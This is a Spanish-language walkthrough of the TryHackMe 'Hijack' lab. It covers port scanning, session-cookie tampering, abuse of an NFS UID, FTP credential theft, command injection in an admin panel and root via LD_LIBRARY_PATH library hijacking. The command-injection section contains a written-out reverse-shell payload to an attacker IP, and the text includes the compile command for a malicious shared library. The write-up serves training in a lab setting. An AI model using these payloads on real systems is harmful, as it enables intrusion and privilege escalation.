<div align="center">
    <img src="./assets/hijack_icon.png" width="400" height="400">
</div>

<div align="center">

# Hijack <!-- omit in toc -->
<!-- Fácil-#228B06 | Media-#BFA907 | Difícil-#A62100 -->
![TryHackMe](https://img.shields.io/badge/Plataforma-TryHackMe-A20606)
![Fácil](https://img.shields.io/badge/Dificultad-Fácil-228B06)

</div>

<br>

<div align="center">

| | |
|---|---|
| **Tags** | [**Cookie Tampering**, **CWE-565: Reliance on Cookies without Validation and Integrity Checking**, **Command Injection**, **Shared Library Hijacking**, **CWE-427: Uncontrolled Search Path Element**] |

</div>

## Índice  <!-- omit in toc -->

- [Escaneos](#escaneos)
- [Investigando servicio web](#investigando-servicio-web)
- [Shell con www-data](#shell-con-www-data)
- [Shell con rick](#shell-con-rick)
- [Shell con root - escalada de privilegios](#shell-con-root---escalada-de-privilegios)


### Escaneos

```shell
nmap -p- --open -sS --min-rate 5000 -Pn -n -v -oG target.log 10.112.169.13
```

```log
# Nmap 7.95 scan initiated Sat Dec 26 12:33:40 2026 as: nmap -p- --open -sS --min-rate 5000 -Pn -n -v -oG target.log 10.112.169.13
# Ports scanned: TCP(65535;1-65535) UDP(0;) SCTP(0;) PROTOCOLS(0;)
Host: 10.112.169.13 ()	Status: Up
Host: 10.112.169.13 ()	Ports: 21/open/tcp//ftp///, 22/open/tcp//ssh///, 80/open/tcp//http///, 111/open/tcp//rpcbind///, 2049/open/tcp//nfs///, 56229/open/tcp/////
# Nmap done at Sat Dec 26 12:34:03 2026 -- 1 IP address (1 host up) scanned in 23.29 seconds
```

```shell
nmap -p21,22,80,111,2049,56229 -sV -sC -v -oN openPorts.log 10.112.169.13
```

```log
# Nmap 7.95 scan initiated Sat Dec 26 12:34:32 2026 as: nmap -p21,22,80,111,2049,56229 -sV -sC -v -oN openPorts.log 10.112.169.13
Nmap scan report for hijack.thm (10.112.169.13)
Host is up (0.087s latency).

PORT      STATE SERVICE VERSION
21/tcp    open  ftp     vsftpd 3.0.3
22/tcp    open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.10 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 94:ee:e5:23:de:79:6a:8d:63:f0:48:b8:62:d9:d7:ab (RSA)
|   256 42:e9:55:1b:d3:f2:04:b6:43:b2:56:a3:23:46:72:c7 (ECDSA)
|_  256 27:46:f6:54:44:98:43:2a:f0:59:ba:e3:b6:73:d3:90 (ED25519)
80/tcp    open  http    Apache httpd 2.4.18 ((Ubuntu))
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-server-header: Apache/2.4.18 (Ubuntu)
|_http-title: Home
| http-cookie-flags: 
|   /: 
|     PHPSESSID: 
|_      httponly flag not set
111/tcp   open  rpcbind 2-4 (RPC #100000)
| rpcinfo: 
|   program version    port/proto  service
|   100227  2,3         2049/tcp   nfs_acl
|   100227  2,3         2049/tcp6  nfs_acl
|   100227  2,3         2049/udp   nfs_acl
|_  100227  2,3         2049/udp6  nfs_acl
2049/tcp  open  nfs_acl 2-3 (RPC #100227)
56229/tcp open  mountd  1-3 (RPC #100005)
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

Read data files from: /usr/bin/../share/nmap
Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Sat Dec 26 12:34:50 2026 -- 1 IP address (1 host up) scanned in 17.74 seconds
```

### Investigando servicio web

Tenemos varios puertos abiertos, nótese que el puerto `21/FTP` no mostró la característica de entrar como 'anonymous' en el escaneo de `nmap`, así que pasamos directamente al puerto `80/HTTP`, donde está corriendo un servicio web, en el navbar tenemos varias opciones, por ahora la única a la que no podemos acceder es en **Administration**; por el momento para entender bien cómo está funcionando la web y qué se está enviando desde el servidor, crearemos una cuenta en **Sign up**; tras crearla no veremos muchos apartados en el landing page, pero si vemos nuestra cookie, veremos que está codificada en **base64** y algunos caracteres en _URL encode_, así que llevamos el valor de la cookie a [cyberchef](https://gchq.github.io/CyberChef/), decofificamos de URL y luego base64, veremos que tendremos un formato de `usuario:md5`, si intentamos crackear ese formato con `john` no retornará nada, pero si tomamos el formato, luego escribimos la contraseña y generamos un hash **md5** a partir de de ella, es exactamente el mismo que está en la cookie

<div align="center">
    <img src="./assets/web_homepage.png">
    <br>
    <em>Homepage - Navbar</em>
    <br><br>
    <img src="./assets/signup.png">
    <br>
    <em>Registro - signup</em>
    <br><br>
    <img src="./assets/session_cookie.png">
    <br>
    <em>Cookie de sesión</em>
    <br><br>
    <img src="./assets/cyberchef_decode.png">
    <br>
    <em>Decodificado en CyberChef</em>
    <br><br>
    <img src="./assets/hash_compare.png">
    <br>
    <em>Comparando Hashes</em>
</div>

<br><br>

Por ahora esto lo dejaremos por aquí ya que intentar fuerza bruta podría demorar mucho tiempo y existen otros servicios disponibles. Ya que mencionamos anteriormente que el servicio `21/FTP` no acepta conexiones 'anonymous' vemos que el NFS de **RPC** está exponiendo algo en el puerto `2049`, lo enumeramos y luego montamos el NFS en nuestra máquina atacante, comprobamos que no podemos ingresar debido a que no tenemos el UID que espera el NFS (_1003_), así que creamos un usuario con ese UID y GID para ingresar al NFS, una vez hayamos creado el grupo y usuario podemos ingresar al NFS que está montado y encontraremos las credenciales para ingresar por el puerto `21/FTP`

> [!TIP]
> El usuario se puede crear con los siguientes comandos (recuerden que hay que crear el grupo antes)
>
> `sudo groupadd admin -g 1003`
>
> `sudo useradd admin -s /bin/bash -u 1003 -e 2026-12-27 -g admin`

<br>

<div align="center">
    <img src="./assets/nfs_denied.png">
    <br>
    <em>Montado del NFS y UID/GID del usuario</em>
    <br><br>
    <img src="./assets/ftp_creds.png">
    <br>
    <em>Credenciales del servicio <code>21/FTP</code></em>
    <br><br>
</div>

<br><br>

Ahora que tenemos las credenciales para ingresar por el puerto `21/FTP`, ingresamos y extraemos los archivos `.from_admin.txt` y `.passwords_list.txt`, si leemos el archivo `from_admin` será un mensaje que dejó el **admin** a los demas usuarios, el otro es un archivo con 150 contraseñas para probar, sin embargo, hay un "__rate limiter__" que dejó el usuario **rick**; luego tendríamos que saber dónde usar esas contraseñas, tras probar en ambos SSH y HTTP; podremos notar que el HTTP es el que hay que hacer el ataque diccionario (__Brute Force__) ya que tras probar con `hydra` obtendremos un baneo de ~5min. Así que lo que haré es desarrollar un script y en lugar de aplicar fuerza bruta, intentaré cambiar la cookie de la sesión haciendo **_Cookie Tampering_** hasta que logremos acceder a la cookie que necesitamos, una vez que la encontramos simplemente ingresamos como **admin**

> [!TIP]
> Puedes encontrar el [script aquí](./assets/bruteforce.py)

<br>

<div align="center">
    <img src="./assets/ftp_get.png">
    <br>
    <em>Extrayendo archivo del servicio <code>21/FTP</code></em>
    <br><br>
    <img src="./assets/from_admin.png">
    <br>
    <em>Nota de <strong>admin</strong></em>
    <br><br>
    <img src="./assets/http_ban.png">
    <br>
    <em>Baneo tras ataque de Fuerza Bruta (BruteForce)</em>
    <br><br>
    <img src="./assets/web_admin_pass.png">
    <br>
    <em>Contraseña y cookie de <strong>admin</strong> encontrada</em>
    <br><br>
    <img src="./assets/admin_login.png">
    <br>
    <em>Login con <strong>admin</strong> - Administrator panel</em>
</div>

<br><br>

### Shell con www-data

Como podemos notar, esto está listando los servicios del sistema y avisa si están corriendo, no están corriendo o no existen. Tras compararlo con nuestro sistema y buscar algo que pudiese ser útil, surgen preguntas como: "Incluso si encontrase algo que sirva ¿Qué podría hacer con eso?" o también: "¿De qué forma se pueden listar los servicios según el resultado que estamos viendo?", si piensas bien las preguntas anteriores la respuesta es simple "**Command Injection**"; así que directamente enviamos una Shell Reverse y logramos acceder como **www-data**

> [!TIP]
> Payload para la Shell Reverse:
>
> `test && /bin/bash -c '/bin/bash -i >& /dev/tcp/192.168.137.54/4444 0>&1'`

<br>

<div align="center">
    <img src="./assets/cmd_injection.png">
    <br>
    <em>Inyección de comandos - Command Injection</em>
    <br><br>
    <img src="./assets/rev_shell.png">
    <br>
    <em>Shell Reverse</em>
</div>

<br><br>

### Shell con rick

Una vez que entramos, si listamos usuarios notaremos una incongruencia con respecto a los directorios que existen en el directorio `/home` ya que habrán directorios para el usuario **rick** y **ftpuser** pero en el archivo `/etc/passwd` encontraremos un tercer usuario llamado **vagrant**; por ahora eso lo dejaremos de esa forma, en el directorio `/var/www/html/` encontraremos el archivo `config.php` que tiene las credenciales para ingresar con el usuario **rick**, ingresamos y encontramos el primer flag 'user.txt'

<div align="center">
    <img src="./assets/enum_users.png">
    <br>
    <em>Enumeración de usuarios</em>
    <br><br>
    <img src="./assets/rick_creds.png">
    <br>
    <em>Credenciales del usuario <strong>rick</strong></em>
    <br><br>
    <img src="./assets/first_flag.png">
    <br>
    <em>Flag 'user.txt'</em>
</div>

<br><br>

### Shell con root - escalada de privilegios

Cuando listamos los permisos de `sudo -l` para el usuario **rick** encontraremos que mantiene la variable de entorno `LD_LIBRARY_PATH`, la cuál es bastante delicada, ya que con ella se pueden escalar privilegios por el "Enlazador Dinámico", mejor conocida como **_Shared Library Hijacking_**. Puedes contrar más información al respecto [en esta página](https://blog.yunolay.com/ld_preload-and-ld_library_path-abuse-via-sudo/); así que en este caso simplemente escribo el programa malicioso en `C` en mi máquina atacante y lo traigo hasta la máquina objetivo, identificamos la librería vulnerable, compilamos, ejecutamos de la forma indicada y elevamos privilegios, conseguimos el flag 'root.txt'

> [!NOTE]
> También puedes visitar [esta página](https://hackfa.st/Offensive-Security/Linux-Environment/Privilege-Escalation/Environment-Variables/LD_LIBRARY_PATH/#steps-to-identify-and-exploit-ld_library_path)
>
> Puedes encontrar [el programa de C aquí](./assets/evil.c)
>
> La forma de compilar es:
>
> `gcc -fPIC -shared -o libcrypt.so.1 evil.c`

<div align="center">
    <img src="./assets/evil_program.png">
    <br>
    <em>Programa de <code>C</code> malicioso</em>
    <br><br>
    <img src="./assets/root_flag.png">
    <br>
    <em>Flag 'root.txt'</em>
</div>

<br><br>

---

<div align="center">

**HellHound DevSecOps**<br>
*Ciberseguridad, Análisis de Sistemas & Reports*

[![GitHub](https://img.shields.io/badge/GitHub-181717?style=flat&logo=github&logoColor=white)](https://github.com/xhellhoundx/)
[![YouTube](https://img.shields.io/badge/YouTube-FF0000?style=flat&logo=youtube&logoColor=white)](https://www.youtube.com/@H3llH0undDSO)
[![X](https://img.shields.io/badge/X-000000?style=flat&logo=x&logoColor=white)](https://x.com/hellhoundso)

</div>